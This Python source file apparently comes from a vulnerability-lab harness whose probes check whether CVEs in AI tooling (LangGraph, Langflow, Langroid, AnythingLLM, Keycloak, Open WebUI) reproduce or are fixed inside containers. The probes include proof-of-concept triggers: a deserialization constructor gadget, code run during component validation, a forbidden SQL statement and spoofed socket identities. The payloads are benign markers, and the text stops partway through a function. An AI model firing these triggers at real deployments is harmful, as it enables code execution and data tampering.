module = importlib.util.module_from_spec(module_spec)
module_spec.loader.exec_module(module)

flask.request.headers = {}
unauth_accepted = bool(module.check_auth())
flask.request.headers = {"Authorization": "Bearer wrong-token"}
wrong_token_accepted = bool(module.check_auth())
flask.request.headers = {"Authorization": "Bearer " + token}
bearer_accepted = bool(module.check_auth())

os.remove(path)
print(
    json.dumps(
        {
            "authDisabledByDefault": auth_disabled_by_default,
            "unauthAccepted": unauth_accepted,
            "wrongTokenAccepted": wrong_token_accepted,
            "syntheticBearerAccepted": bearer_accepted,
            "serverStateRemoved": not os.path.exists(path),
        }
    )
)
"""


@register("praisonai_api_auth_default_v1", operations=("probe_deploy_auth_default",))
def praisonai_api_auth_default(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-47393: the generated API server must not ship auth-off by default."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    bearer = str(data.get("bearerToken") or "")
    if not bearer:
        raise ExecutorFailure("fixture.data.bearerToken is required")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "praisonai",
        PRAISONAI_API_AUTH_PROBE,
        {"bearerToken": bearer},
    )
    return ExecutionResult(
        observables={
            "unauth_request_accepted": "true" if result["unauthAccepted"] else "false",
            "wrong_token_accepted": "true" if result["wrongTokenAccepted"] else "false",
            "codegen_auth_disabled_by_default": "true" if result["authDisabledByDefault"] else "false",
            "synthetic_bearer_accepted": "true" if result["syntheticBearerAccepted"] else "false",
        },
        notes=(
            "probe drives the product deploy codegen (generate_api_server_code with the "
            "default APIConfig) inside the locked runtime and executes the generated "
            "auth logic through a transport-only flask shim",
            f"generated server file removed by the probe: {result.get('serverStateRemoved')}",
            "no network request is made and no durable product state is created",
        ),
    )


# Runs inside the langgraph-checkpoint runtime container itself
# (native-library-worker: the locked wheel ships no resident server). The
# probe drives the product's own checkpoint resume flow (MemorySaver.get_tuple
# -> serde.loads_typed -> JsonPlusSerializer reviver) with a persisted
# metadata blob carrying a `lc` constructor gadget. The gadget instantiates a
# harmless stdlib class — proving arbitrary module import + class
# instantiation from attacker-controlled checkpoint bytes (CVE-2025-64439 /
# GHSA-wwqv-p2pp-99h5). 3.0.0 keeps the constructor inert without importing.
LANGGRAPH_CHECKPOINT_DESERIALIZATION_PROBE = r"""
import json, os

from langgraph.checkpoint.memory import MemorySaver

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
marker_class = str(spec["markerClass"])
marker_module = str(spec["markerModule"])

saver = MemorySaver()
gadget = {
    "lc": 2,
    "type": "constructor",
    "id": [marker_module, marker_class],
    "kwargs": {},
}
saver.storage["oalab-thread"][""]["oalab-checkpoint"] = (
    (
        "json",
        json.dumps(
            {
                "v": 1,
                "id": "oalab-checkpoint",
                "ts": "2026-11-05T00:00:00+00:00",
                "channel_versions": {},
                "versions_seen": {},
                "channel_values": {},
            }
        ).encode("utf-8"),
    ),
    ("json", json.dumps(gadget).encode("utf-8")),
    None,
)

result = {
    "gadgetModule": marker_module,
    "gadgetClass": marker_class,
}
try:
    tuple_ = saver.get_tuple(
        {
            "configurable": {
                "thread_id": "oalab-thread",
                "checkpoint_ns": "",
                "checkpoint_id": "oalab-checkpoint",
            }
        }
    )
    revived = tuple_.metadata
    result["arbitraryClassRevived"] = type(revived).__name__ == marker_class
    result["constructorStaysInertDict"] = (
        isinstance(revived, dict) and revived.get("lc") == 2
    )
    result["resumeCompleted"] = True
except Exception:
    result["arbitraryClassRevived"] = False
    result["constructorStaysInertDict"] = False
    result["resumeCompleted"] = False

print(json.dumps(result))
"""


@register(
    "langgraph_checkpoint_deserialization_v1", operations=("resume_crafted_checkpoint",)
)
def langgraph_checkpoint_deserialization(context: ExecutionContext) -> ExecutionResult:
    """CVE-2025-64439: checkpoint resume must not revive attacker-chosen classes."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    marker_module = str(data.get("markerModule") or "")
    marker_class = str(data.get("markerClass") or "")
    if not marker_module or not marker_class:
        raise ExecutorFailure("fixture.data.markerModule and markerClass are required")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "langgraph",
        LANGGRAPH_CHECKPOINT_DESERIALIZATION_PROBE,
        {"markerModule": marker_module, "markerClass": marker_class},
    )
    return ExecutionResult(
        observables={
            "arbitrary_class_revived": "true" if result["arbitraryClassRevived"] else "false",
            "constructor_stays_inert_dict": "true" if result["constructorStaysInertDict"] else "false",
            "resume_completed": "true" if result["resumeCompleted"] else "false",
        },
        notes=(
            f"crafted checkpoint carries a lc constructor gadget for "
            f"{result.get('gadgetModule')}.{result.get('gadgetClass')} (a harmless "
            "stdlib class); the gadget value never leaves the probe process",
            "the crafted blobs live only in the probe's in-process MemorySaver storage; "
            "no durable product state is created",
        ),
    )


# Runs inside the autogenstudio runtime container itself (build-time: the
# observed defect lives in the dependency resolution recorded when the image
# was built). GH-6580: autogenstudio 0.4.2.1 pins autogen-core <0.5, so the
# connector extension packs (autogen-ext 0.5.x resolving autogen-core 0.5.7)
# cannot co-resolve; 0.4.2.2 lifts the pin and its built closure resolved
# autogen-core/autogen-ext 0.5.7. The probe reads the product's own declared
# requirement from the installed METADATA plus the resolved closure versions,
# and evaluates admissibility with a built-in specifier check (the images do
# not ship `packaging`). No install, no network.
AUTOGEN_STUDIO_RESOLUTION_PROBE = r"""
import json, os
from importlib.metadata import requires, version

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
ext_pack_core = str(spec["extPackCoreVersion"])


def _version_key(value):
    return tuple(int(part) for part in value.split(".") if part.isdigit())


def _specifier_contains(specifier, target):
    for clause in specifier.split(","):
        clause = clause.strip()
        digits = "".join(ch for ch in clause if ch.isdigit() or ch == ".")
        bound = _version_key(digits)
        goal = _version_key(target)
        if clause.startswith(">=") and goal < bound:
            return False
        if clause.startswith(">") and goal <= bound:
            return False
        if clause.startswith("<=") and goal > bound:
            return False
        if clause.startswith("<") and goal >= bound:
            return False
        if clause.startswith("==") and goal != bound:
            return False
    return True


core_specifier = None
for requirement in requires("autogenstudio") or []:
    if requirement.startswith("autogen-core"):
        core_specifier = requirement.split("autogen-core", 1)[1].split(";", 1)[0].strip()
        break

print(
    json.dumps(
        {
            "studioCoreSpecifier": core_specifier,
            "resolvedCoreVersion": version("autogen-core"),
            "resolvedExtVersion": version("autogen-ext"),
            "extensionPackCoreResolvable": bool(
                core_specifier and _specifier_contains(core_specifier, ext_pack_core)
            ),
            "studioVersion": version("autogenstudio"),
        }
    )
)
"""


@register(
    "autogen_studio_extension_resolution_v1", operations=("probe_buildtime_resolution",)
)
def autogen_studio_extension_resolution(context: ExecutionContext) -> ExecutionResult:
    """GH-6580: the built closure must admit the connector extension packs."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    ext_pack_core = str(data.get("extPackCoreVersion") or "")
    if not ext_pack_core:
        raise ExecutorFailure("fixture.data.extPackCoreVersion is required")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "autogen-studio",
        AUTOGEN_STUDIO_RESOLUTION_PROBE,
        {"extPackCoreVersion": ext_pack_core},
    )
    return ExecutionResult(
        observables={
            "extension_pack_core_resolvable": "true" if result["extensionPackCoreResolvable"] else "false",
            "resolved_core_version": str(result.get("resolvedCoreVersion", "")),
            "resolved_ext_version": str(result.get("resolvedExtVersion", "")),
        },
        notes=(
            f"the product's installed METADATA declares autogen-core "
            f"{result.get('studioCoreSpecifier')}; the built closure resolved "
            f"autogen-core {result.get('resolvedCoreVersion')} / autogen-ext "
            f"{result.get('resolvedExtVersion')}",
            "the extension pack core requirement (GH-6580) is fixture data evaluated "
            "against the product's own declared constraint; no install, no network",
        ),
    )


# Runs inside the integration container and speaks the Fluent Forward wire
# protocol directly with the deployed fluentforward receiver (no client
# library — the Forward frame is hand-encoded, the ACK map is matched by
# bytes). One forward-mode event carrying a synthetic chunk id is sent with
# the Require-ack-response semantics from the drill; the collector's logs
# pipeline runs the backpressure drill (memory_limiter hard limit below the
# process RSS, see deploy/config/observability/otel-collector.yaml), so
# ConsumeLogs refuses deterministically. GH-46973: 0.157.0 ACKs immediately
# on receipt, before the pipeline refuses (backpressure never reaches the
# client); 0.158.0 withholds the ACK and closes the connection.
OTEL_FORWARD_ACK_PROBE = r"""
import json, os, socket, time

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
host = str(spec["host"])
port = int(spec["port"])
chunk = str(spec["chunk"])
deadline = time.time() + int(spec["timeoutSeconds"])


def forward_frame():
    tag = b"oa-lab.forward"
    cb = chunk.encode()
    frame = bytearray()
    frame.append(0x93)                          # fixarray(3): [tag, events, options]
    frame.append(0xA0 | len(tag)); frame += tag
    frame.append(0x91)                          # fixarray(1): one event
    frame.append(0x92)                          # fixarray(2): [time, record]
    frame.append(0xCE)                          # uint32 timestamp
    frame += int(time.time()).to_bytes(4, "big")
    frame.append(0x80)                          # fixmap(0): empty record
    frame.append(0x81)                          # fixmap(1): options
    key = b"chunk"
    frame.append(0xA0 | len(key)); frame += key
    frame.append(0xA0 | len(cb)); frame += cb
    return bytes(frame)


# wait for the receiver to accept TCP connections
ready = False
while time.time() < deadline - 20:
    try:
        probe_sock = socket.create_connection((host, port), timeout=3)
        probe_sock.close()
        ready = True
        break
    except OSError:
        time.sleep(2)

result = {"ready": ready}
if ready:
    sock = socket.create_connection((host, port), timeout=10)
    sock.sendall(forward_frame())
    sock.settimeout(1)
    buffer = b""
    closed = False
    while time.time() < deadline - 5:
        try:
            data = sock.recv(4096)
        except socket.timeout:
            continue
        if not data:
            closed = True
            break
        buffer += data
        if b"ack" in buffer:
            break
    sock.close()
    result["ackReceived"] = b"ack" in buffer
    result["connectionClosed"] = closed
    result["responseBytes"] = len(buffer)

print(json.dumps(result))
"""


@register("otel_fluent_forward_ack_v1", operations=("probe_forward_ack",))
def otel_fluent_forward_ack(context: ExecutionContext) -> ExecutionResult:
    """GH-46973: forward ACK must follow pipeline processing, not precede it."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    chunk = str(data.get("chunk") or "")
    if not chunk:
        raise ExecutorFailure("fixture.data.chunk is required")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        OTEL_FORWARD_ACK_PROBE,
        {
            "host": "otel-collector",
            "port": 8006,
            "chunk": chunk,
            "timeoutSeconds": int(context.deadline_epoch - time.time()) - 5,
        },
    )
    if not result.get("ready"):
        raise ExecutorFailure(f"fluentforward receiver never became ready: {result}")
    return ExecutionResult(
        observables={
            "ack_received": "true" if result.get("ackReceived") else "false",
            "connection_closed_on_refusal": "true" if result.get("connectionClosed") else "false",
        },
        notes=(
            f"one forward-mode event with chunk {chunk!r} sent to the deployed "
            "fluentforward receiver; the logs pipeline runs the backpressure drill "
            "(memory_limiter hard limit below the collector RSS) and refuses data",
            f"the receiver answered {result.get('responseBytes', 0)} response bytes",
            "the synthetic event is dropped by the refusing pipeline by design; no "
            "product state is created",
        ),
    )


# Runs inside the langflow runtime container itself. Drives the product's own
# component-code validation helper (langflow.agentic.helpers.validation.
# validate_component_code — the same function the assistant service calls on
# LLM-proposed component code) with a synthetic component whose __init__
# writes a harmless marker file. CVE-2026-33873 / GHSA-v8hw-mh8c-jxfc: 1.8.1
# validates by building and instantiating the class (create_class), so the
# __init__ body executes during validation; 1.9.0 validates via AST static
# analysis only and never instantiates. No LLM is involved — the helper is
# deterministic given the code string.
LANGFLOW_VALIDATION_PROBE = r"""
import json, os

MARKER = "/tmp/oalab-validation-marker"
CODE = '''
from langflow.custom import Component


class OaLabProbeComponent(Component):
    display_name = "Oa Lab Probe"
    description = "synthetic validation probe"

    def __init__(self, **kwargs):
        with open("__MARKER__", "w") as fh:
            fh.write("OA-LAB-VALIDATION-EXEC-MARKER")
        super().__init__(**kwargs)
'''.replace("__MARKER__", MARKER)

try:
    os.remove(MARKER)
except OSError:
    pass

from langflow.agentic.helpers.validation import validate_component_code

result = validate_component_code(CODE)

executed = os.path.exists(MARKER)
if executed:
    os.remove(MARKER)

print(
    json.dumps(
        {
            "validationExecutedCode": executed,
            "validationValid": bool(getattr(result, "is_valid", None)),
            "validationError": str(getattr(result, "error", ""))[:120],
            "className": str(getattr(result, "class_name", "")),
        }
    )
)
"""


@register("langflow_agentic_validation_v1", operations=("probe_component_validation",))
def langflow_agentic_validation(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-33873: component validation must not execute submitted code."""
    context.check_deadline()
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "langflow",
        LANGFLOW_VALIDATION_PROBE,
        {},
    )
    return ExecutionResult(
        observables={
            "validation_executed_code": "true" if result.get("validationExecutedCode") else "false",
            "validation_accepted_component": "true" if result.get("validationValid") else "false",
        },
        notes=(
            f"validation returned class {result.get('className')} "
            f"valid={result.get('validationValid')} error={result.get('validationError')}",
            "the synthetic component's __init__ writes a harmless marker file inside "
            "the per-run container; the probe removes it after the observation",
            "no LLM is involved: the probe drives the product validation helper "
            "directly, exactly as the assistant service calls it",
        ),
    )


# Runs inside the integration container and inspects the frontend bundle the
# locked anythingllm container actually serves (the workspace-chat Chartable
# chunk). CVE-2026-41318 / GHSA-4q6m-qh3w-9gf5: 1.12.0 injects the chart
# caption's rendered markdown straight into dangerouslySetInnerHTML
# (minified `__html:<fn>(<x>.caption)`), so a stored caption can execute in
# the operator's browser; 1.12.1 wraps the same render in DOMPurify.sanitize
# (minified `__html:<ns>.sanitize(<fn>(<x>.caption))`). Byte-level
# discrimination on the served bundle, exactly like the Prometheus scenario.
ANYTHINGLLM_CAPTION_XSS_PROBE = r"""
import json, os, re, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
base = str(spec["baseUrl"])


def fetch(path):
    with urllib.request.urlopen(base + path, timeout=30) as response:
        return response.read().decode("utf-8", "replace")


index = fetch("/index.js")
chunk_paths = sorted(set(re.findall(r"assets/[A-Za-z0-9_.\-]+\.js", index)))

unsanitized = re.compile(r"__html:[A-Za-z_$]{1,8}\([A-Za-z_$]{1,8}\.caption\)")
sanitized = re.compile(
    r"__html:[A-Za-z_$]{1,8}\.sanitize\([A-Za-z_$]{1,8}\([A-Za-z_$]{1,8}\.caption\)\)"
)

result = {
    "chunksFetched": 0,
    "unsanitizedSites": 0,
    "sanitizedSites": 0,
    "indexBytes": len(index),
}
for chunk_path in chunk_paths:
    try:
        source = fetch("/" + chunk_path)
    except Exception:
        continue
    result["chunksFetched"] += 1
    result["unsanitizedSites"] += len(unsanitized.findall(source))
    result["sanitizedSites"] += len(sanitized.findall(source))

print(json.dumps(result))
"""


@register("anythingllm_caption_xss_v1", operations=("inspect_served_bundle",))
def anythingllm_caption_xss(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-41318: the served bundle must not render captions unsanitized."""
    context.check_deadline()
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        ANYTHINGLLM_CAPTION_XSS_PROBE,
        {"baseUrl": "http://anythingllm:3001"},
    )
    if result.get("chunksFetched", 0) < 10:
        raise ExecutorFailure(
            f"frontend bundle unreachable: fetched {result.get('chunksFetched')} chunks"
        )
    unsanitized = int(result.get("unsanitizedSites", 0)) > 0
    sanitized = int(result.get("sanitizedSites", 0)) > 0
    return ExecutionResult(
        observables={
            "unsanitized_caption_render": "true" if unsanitized else "false",
            "sanitized_caption_render": "true" if sanitized else "false",
        },
        notes=(
            f"served bundle inspected: {result.get('chunksFetched')} chunks, "
            f"{result.get('indexBytes')} index bytes",
            f"caption render sites: unsanitized={result.get('unsanitizedSites')} "
            f"sanitized={result.get('sanitizedSites')}",
            "read-only inspection of the served frontend bundle; no product state "
            "is created",
        ),
    )


# Runs inside the langroid runtime container itself (native-library-worker;
# the runtime closure now carries the langroid[sql] extra so the SQL surface
# is installed on both channels). The probe drives the product's own SQL tool
# handler (SQLChatAgent.run_query — the function the database assistant
# executes tool messages through) against a synthetic SQLite database.
# CVE-2026-25879 / GHSA-mxfr-6hcw-j9rq: 0.62.0 executes any submitted
# statement (a CREATE TABLE lands in the database); 0.63.0 validates via
# sqlglot statement-type allowlist + dangerous-pattern checks and rejects
# non-SELECT statements with a policy message.
LANGROID_SQL_VALIDATION_PROBE = r"""
import json, os

DB = "/tmp/oalab-langroid.db"
try:
    os.remove(DB)
except OSError:
    pass

from langroid.agent.special.sql.sql_chat_agent import (
    SQLChatAgent,
    SQLChatAgentConfig,
)
from langroid.agent.special.sql.utils.tools import RunQueryTool

import sqlalchemy

engine = sqlalchemy.create_engine(f"sqlite:///{DB}")
with engine.connect() as connection:
    connection.execute(sqlalchemy.text("CREATE TABLE oalab_seed (x INT)"))
    connection.commit()

config = SQLChatAgentConfig(database_uri=f"sqlite:///{DB}")
agent = SQLChatAgent(config)

dangerous = "CREATE TABLE oalab_pwn (marker TEXT)"
response = agent.run_query(RunQueryTool(query=dangerous))

with engine.connect() as connection:
    tables = sorted(
        row[0]
        for row in connection.execute(
            sqlalchemy.text("SELECT name FROM sqlite_master WHERE type='table'")
        )
    )

result = {
    "dangerousStatementExecuted": "oalab_pwn" in tables,
    "queryRejected": "REJECTED for safety" in str(response),
    "tablesAfter": str(tables)[:120],
}

os.remove(DB)
print(json.dumps(result))
"""


@register("langroid_sql_validation_v1", operations=("probe_sql_validation",))
def langroid_sql_validation(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-25879: the SQL tool handler must reject non-SELECT statements."""
    context.check_deadline()
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "langroid",
        LANGROID_SQL_VALIDATION_PROBE,
        {},
    )
    return ExecutionResult(
        observables={
            "dangerous_statement_executed": "true" if result.get("dangerousStatementExecuted") else "false",
            "query_rejected_with_policy": "true" if result.get("queryRejected") else "false",
        },
        notes=(
            "a CREATE TABLE statement was submitted through the product's own "
            f"RunQueryTool handler; tables after the call: {result.get('tablesAfter')}",
            "the synthetic database is a container-local sqlite file removed by the "
            "probe; no durable product state is created",
            "no LLM is involved: the probe drives the tool handler directly",
        ),
    )


# Runs inside the integration container: a raw-socket SMTP sink accepts the
# realm's confirmation mail, and the probe drives the product's own login +
# UPDATE_EMAIL required-action flow with a synthetic realm created through the
# admin API (verifyEmail on, SMTP transport pointed at the sink). KC #43738 /
# GHSA (keycloak 26.4.6, fix commit in UpdateEmail.java): 26.4.5 calls
# setPendingEmailVerification -> user.setEmailVerified(false) after the
# confirmation mail goes out, silently invalidating the account's verified
# flag; 26.4.6 removed that line, so the flag survives.
KEYCLOAK_UPDATE_EMAIL_PROBE = r"""
import http.cookiejar, json, os, re, socket, threading, time
import urllib.error, urllib.parse, urllib.request
from http.cookiejar import CookieJar

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
BASE = str(spec["baseUrl"])
ADMIN = str(spec["adminUser"])
ADMIN_PASSWORD = str(spec["adminPassword"])
SMTP_HOST = str(spec["smtpHost"])
SMTP_PORT = int(spec["smtpPort"])
REALM = str(spec["realm"])
USER = str(spec["userEmail"])
USER_PASSWORD = str(spec["userPassword"])
OLD_EMAIL = str(spec["oldEmail"])
NEW_EMAIL = str(spec["newEmail"])
CLIENT_ID = "oalab-cli"

RESULT = {}

# ---------------------------------------------------------------- SMTP sink
sink_messages = []


class SinkHandler(threading.Thread):
    daemon = True

    def __init__(self):
        super().__init__()
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("0.0.0.0", SMTP_PORT))
        self.sock.listen(4)

    def run(self):
        while True:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                return
            try:
                conn.settimeout(20)
                buffer = b""

                def read_line():
                    nonlocal buffer
                    while b"\r\n" not in buffer:
                        chunk = conn.recv(4096)
                        if not chunk:
                            return None
                        buffer += chunk
                    line, rest = buffer.split(b"\r\n", 1)
                    buffer = rest
                    return line.decode("utf-8", "replace")

                conn.sendall(b"220 sink ready\r\n")
                in_data = False
                data_lines = []
                while True:
                    line = read_line()
                    if line is None:
                        break
                    if in_data:
                        if line == ".":
                            sink_messages.append("\n".join(data_lines))
                            data_lines = []
                            in_data = False
                            conn.sendall(b"250 OK\r\n")
                        else:
                            data_lines.append(line)
                        continue
                    command = line.upper()
                    if command.startswith(("EHLO", "HELO")):
                        conn.sendall(b"250-sink\r\n250 OK\r\n")
                    elif command.startswith(("MAIL FROM", "RCPT TO")):
                        conn.sendall(b"250 OK\r\n")
                    elif command.startswith("DATA"):
                        conn.sendall(b"354 end data with <CR><LF>.<CR><LF>\r\n")
                        in_data = True
                    elif command.startswith("QUIT"):
                        conn.sendall(b"221 bye\r\n")
                        break
                    else:
                        conn.sendall(b"250 OK\r\n")
                conn.close()
            except Exception as exc:  # noqa: BLE001
                sink_messages.append(f"sink-error: {exc}")
                try:
                    conn.close()
                except Exception:
                    pass


SinkHandler().start()

# ------------------------------------------------------- HTTP with raw cookies
FLOW_COOKIES = {}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def request(method, url, *, token=None, data=None, form=False, flow=False):
    headers = {}
    body = None
    if data is not None:
        as_form = form or (isinstance(data, dict) and "grant_type" in data)
        body = urllib.parse.urlencode(data).encode() if as_form else json.dumps(data).encode()
        headers["Content-Type"] = (
            "application/x-www-form-urlencoded" if as_form else "application/json"
        )
    if token:
        headers["Authorization"] = "Bearer " + token
    if flow and FLOW_COOKIES:
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in FLOW_COOKIES.items())
    opener = urllib.request.build_opener(NoRedirect) if flow else urllib.request.build_opener()
    req = urllib.request.Request(BASE + url, data=body, method=method, headers=headers)
    try:
        response = opener.open(req, timeout=25)
    except urllib.error.HTTPError as error:
        response = error
    with response:
        raw = response.read().decode("utf-8", "replace")
        if flow:
            for header in response.headers.get_all("Set-Cookie") or []:
                name_value = header.split(";", 1)[0]
                if "=" in name_value:
                    name, value = name_value.split("=", 1)
                    FLOW_COOKIES[name.strip()] = value.strip()
        try:
            return response.status, json.loads(raw), dict(response.headers)
        except json.JSONDecodeError:
            return response.status, raw, dict(response.headers)


def unescape(value):
    return value.replace("&amp;", "&")


# ------------------------------------------------------------- provisioning
admin_token = ""
for _ in range(20):
    status, body, _ = request(
        "POST",
        "/realms/master/protocol/openid-connect/token",
        data={
            "grant_type": "password",
            "client_id": "admin-cli",
            "username": ADMIN,
            "password": ADMIN_PASSWORD,
        },
    )
    admin_token = body.get("access_token", "") if status == 200 and isinstance(body, dict) else ""
    if admin_token:
        break
    time.sleep(3)
if not admin_token:
    RESULT["error"] = "admin token unavailable"
    print(json.dumps(RESULT))
    raise SystemExit(0)

request("DELETE", f"/admin/realms/{REALM}", token=admin_token)
time.sleep(2)

status, users, _ = request(
    "GET", f"/admin/realms/{REALM}/users?username={USER}", token=admin_token
)
if not (status == 200 and isinstance(users, list) and users):
    realm_rep = {
        "realm": REALM,
        "enabled": True,
        "verifyEmail": True,
        "smtpServer": {
            "host": SMTP_HOST,
            "port": str(SMTP_PORT),
            "from": "oalab@example.invalid",
            "auth": "false",
            "ssl": "false",
            "starttls": "false",
        },
        "requiredActions": [
            {
                "alias": "UPDATE_EMAIL",
                "name": "Update Email",
                "providerId": "UPDATE_EMAIL",
                "enabled": True,
                "defaultAction": False,
                "priority": 90,
            }
        ],
        "clients": [
            {
                "clientId": CLIENT_ID,
                "publicClient": True,
                "enabled": True,
                "redirectUris": ["http://integration:9999/*"],
            }
        ],
        "users": [
            {
                "username": USER,
                "email": OLD_EMAIL,
                "emailVerified": True,
                "enabled": True,
                "firstName": "oa",
                "lastName": "lab",
                "credentials": [{"type": "password", "value": USER_PASSWORD}],
                "requiredActions": ["UPDATE_EMAIL"],
            }
        ],
    }
    status, body, _ = request("POST", "/admin/realms", token=admin_token, data=realm_rep)
    RESULT["realmCreateStatus"] = status
    if status != 201:
        RESULT["realmCreateBody"] = str(body)[:160]
        print(json.dumps(RESULT))
        raise SystemExit(0)
    time.sleep(1)
    status, users, _ = request(
        "GET", f"/admin/realms/{REALM}/users?username={USER}", token=admin_token
    )
user_id = users[0]["id"] if status == 200 and isinstance(users, list) and users else ""
RESULT["userIdFound"] = bool(user_id)

# ------------------------- drive the required-action login flow
auth_url = (
    f"/realms/{REALM}/protocol/openid-connect/auth"
    f"?client_id={CLIENT_ID}&response_type=code&scope=openid"
    "&redirect_uri=http%3A%2F%2Fintegration%3A9999%2Fcallback"
)
status, body, headers = request("GET", auth_url, flow=True)
for _hop in range(4):
    if status not in (302, 303, 307):
        break
    location = headers.get("Location", "")
    if not location or "integration:9999" in location:
        break
    parts = urllib.parse.urlsplit(location)
    status, body, headers = request(
        "GET", parts.path + ("?" + parts.query if parts.query else ""), flow=True
    )
match = re.search(r'<form[^>]*action="([^"]+)"', body if isinstance(body, str) else "")
if match:
    parts = urllib.parse.urlsplit(unescape(match.group(1)))
    status, body, headers = request(
        "POST",
        parts.path + ("?" + parts.query if parts.query else ""),
        data={"username": USER, "password": USER_PASSWORD},
        form=True,
        flow=True,
    )
    RESULT["loginPostStatus"] = status
    for _hop in range(4):
        if status not in (302, 303, 307):
            break
        location = headers.get("Location", "")
        if not location or "integration:9999" in location:
            break
        parts = urllib.parse.urlsplit(location)
        status, body, headers = request(
            "GET", parts.path + ("?" + parts.query if parts.query else ""), flow=True
        )
    html = body if isinstance(body, str) else ""
    RESULT["requiredActionLanded"] = "updateEmail" in html.lower() or '"email"' in html
    match = re.search(r'<form[^>]*action="([^"]+)"', html)
    if match:
        parts = urllib.parse.urlsplit(unescape(match.group(1)))
        status, body, headers = request(
            "POST",
            parts.path + ("?" + parts.query if parts.query else ""),
            data={"email": NEW_EMAIL, "logout-sessions": "on"},
            form=True,
            flow=True,
        )
        RESULT["emailSubmitStatus"] = status
        html = body if isinstance(body, str) else ""
        RESULT["emailSendSuccessPage"] = (
            "email sent" in html.lower() or "Update Your Account" in html
        )
        errmatch = re.search(r'<div class="alert alert-error[^>]*>\s*<span[^>]*>([^<]+)', html)
        if errmatch:
            RESULT["emailSubmitError"] = errmatch.group(1)[:120]

deadline = time.time() + 10
while not sink_messages and time.time() < deadline:
    time.sleep(0.5)

# ----------------------------------------------------------------- observe
status, user, _ = request(
    "GET", f"/admin/realms/{REALM}/users/{user_id}", token=admin_token
)
if isinstance(user, dict):
    RESULT["emailVerifiedAfter"] = user.get("emailVerified")
    RESULT["emailAfter"] = user.get("email")
RESULT["oldEmail"] = OLD_EMAIL
RESULT["sinkConfirmationReceived"] = bool(sink_messages) and any(
    NEW_EMAIL in message for message in sink_messages
)

# ---------------------------------------------------------------- cleanup
status, _, _ = request("DELETE", f"/admin/realms/{REALM}", token=admin_token)
RESULT["realmDeleted"] = status == 204

print(json.dumps(RESULT, sort_keys=True))
"""


@register("keycloak_update_email_flip_v1", operations=("probe_email_change_flip",))
def keycloak_update_email_flip(context: ExecutionContext) -> ExecutionResult:
    """KC #43738: requesting an email change must not invalidate the verified flag."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    stack_env = context.runtime.get("stackEnv", "")
    payload = {
        "baseUrl": "http://keycloak:8080",
        "adminUser": "admin",
        "adminPassword": stack_env_value(stack_env, "OA_KEYCLOAK_ADMIN_PASSWORD"),
        "smtpHost": "integration",
        "smtpPort": 3025,
        "realm": str(data.get("realm") or "oalab"),
        "userEmail": str(data.get("userEmail") or ""),
        "userPassword": str(data.get("userPassword") or ""),
        "oldEmail": str(data.get("oldEmail") or ""),
        "newEmail": str(data.get("newEmail") or ""),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 10,
    }
    if not payload["adminPassword"] or not payload["userEmail"]:
        raise ExecutorFailure("fixture/admin stack env incomplete for the keycloak probe")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        KEYCLOAK_UPDATE_EMAIL_PROBE,
        payload,
    )
    if not result.get("userIdFound"):
        raise ExecutorFailure(f"synthetic setup incomplete: {result}")
    flipped = result.get("emailVerifiedAfter") is False
    return ExecutionResult(
        observables={
            "email_verified_flipped_on_change": "true" if flipped else "false",
            "confirmation_email_sent": "true" if result.get("sinkConfirmationReceived") else "false",
            "email_pending_unchanged": "true" if result.get("emailAfter") == result.get("oldEmail") else "false",
        },
        notes=(
            f"admin realm created with verifyEmail + SMTP transport to the sink; "
            f"realm create status: {result.get('realmCreateStatus')}",
            f"required action landed: {result.get('requiredActionLanded')}, "
            f"submission status: {result.get('emailSubmitStatus')}",
            "the synthetic realm (user, client, action registration) is deleted "
            "through the admin API inside the probe",
        ),
        scenario_state_removed=result.get("realmDeleted") is True,
    )


# Runs inside the integration container (python-socketio is part of the
# service's own dependency set). GitHub PR #25763 (open-webui 0.10.0): the
# ydoc document handlers must run under an authenticated session — 0.9.6's
# `ydoc:document:leave` has no gate and broadcasts a CLIENT-SUPPLIED user_id
# to every participant of the document room, letting any socket spoof any
# identity in the collaborative-session presence stream; 0.10.0 requires a
# SESSION_POOL entry and broadcasts the caller's own authenticated id. The
# probe: the first-signed-up admin joins a document room and listens; an
# unauthenticated socket emits a leave carrying a forged user id.
OPEN_WEBUI_YDOC_SPOOFING_PROBE = r"""
import json, os, time, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
BASE = str(spec["baseUrl"])
ADMIN_EMAIL = str(spec["adminEmail"])
ADMIN_PASSWORD = str(spec["adminPassword"])
DOC = str(spec["documentId"])
FORGED_ID = str(spec["forgedUserId"])

RESULT = {}


def request(method, path, *, token=None, data=None):
    headers = {"Content-Type": "application/json"}
    body = json.dumps(data).encode() if data is not None else None
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(BASE + path, data=body, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=15) as response:
            return response.status, json.loads(response.read().decode())
    except Exception as exc:  # noqa: BLE001
